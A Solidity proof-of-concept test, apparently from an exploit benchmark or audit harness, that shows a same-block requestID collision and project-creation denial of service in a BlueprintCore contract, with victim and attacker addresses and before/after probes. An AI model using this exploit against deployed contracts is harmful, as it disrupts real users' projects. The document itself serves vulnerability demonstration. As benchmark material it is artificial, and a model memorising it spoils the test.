// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1); // relies on multiple txs landing in the same block

        address victim = vm.addr(0xA11CE);
        address attacker = vm.addr(0xB0B);
        vm.deal(victim, 1 ether);
        vm.deal(attacker, 1 ether);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // ---------- probe BEFORE: victim creates a project (legitimate op) ----------
        vm.startPrank(victim);
        bool okBefore =
            _probe("createProject", address(blueprint), abi.encodeCall(BlueprintCore.createProjectID, ()));
        vm.stopPrank();
        assertTrue(okBefore, "createProject failed before attack");

        // ---------- attack: additional transactions land in the SAME block ----------
        // attacker's own project creation in the same block (same block.timestamp)
        vm.prank(attacker);
        blueprint.createProjectID();

        // victim also issues two proposal requests in the same block with the same
        // base64RecParam but for two DIFFERENT projects: the requestID hash omits
        // projectId, so both derive the identical requestID.
        bytes32 pidA = keccak256("victim-project-A");
        bytes32 pidB = keccak256("victim-project-B");
        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
        string memory serverURL = "https://app.crestal.network";

        vm.startPrank(victim);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(pidA, recParam, serverURL);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(pidB, recParam, serverURL);
        vm.stopPrank();

        // requestID collision: projectId is not mixed into the hash
        assertEq(reqA, reqB, "proposal requestIDs collided in same block");
        assertEq(blueprint.getLatestProposalRequestID(victim), reqB, "latest requestID overwritten");

        // both distinct projects now point to the SAME requestProposalID on-chain,
        // so the backend cannot distinguish / finalize them independently
        (, bytes32 storedA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(pidB);
        assertEq(storedA, storedB, "two projects share one requestID (request overwrite)");
        assertEq(storedA, reqA, "shared requestID matches derived id");

        // ---------- probe AFTER: same legitimate op, same user, same block ----------
        // createProjectID() = keccak(block.timestamp, msg.sender, chainid): the salt
        // contains no nonce, so the second creation in the same block derives the
        // already-used projectId and reverts.
        vm.startPrank(victim);
        bool okAfter =
            _probe("createProject", address(blueprint), abi.encodeCall(BlueprintCore.createProjectID, ()));
        vm.stopPrank();
        assertFalse(okAfter, "operation still works");
    }
}
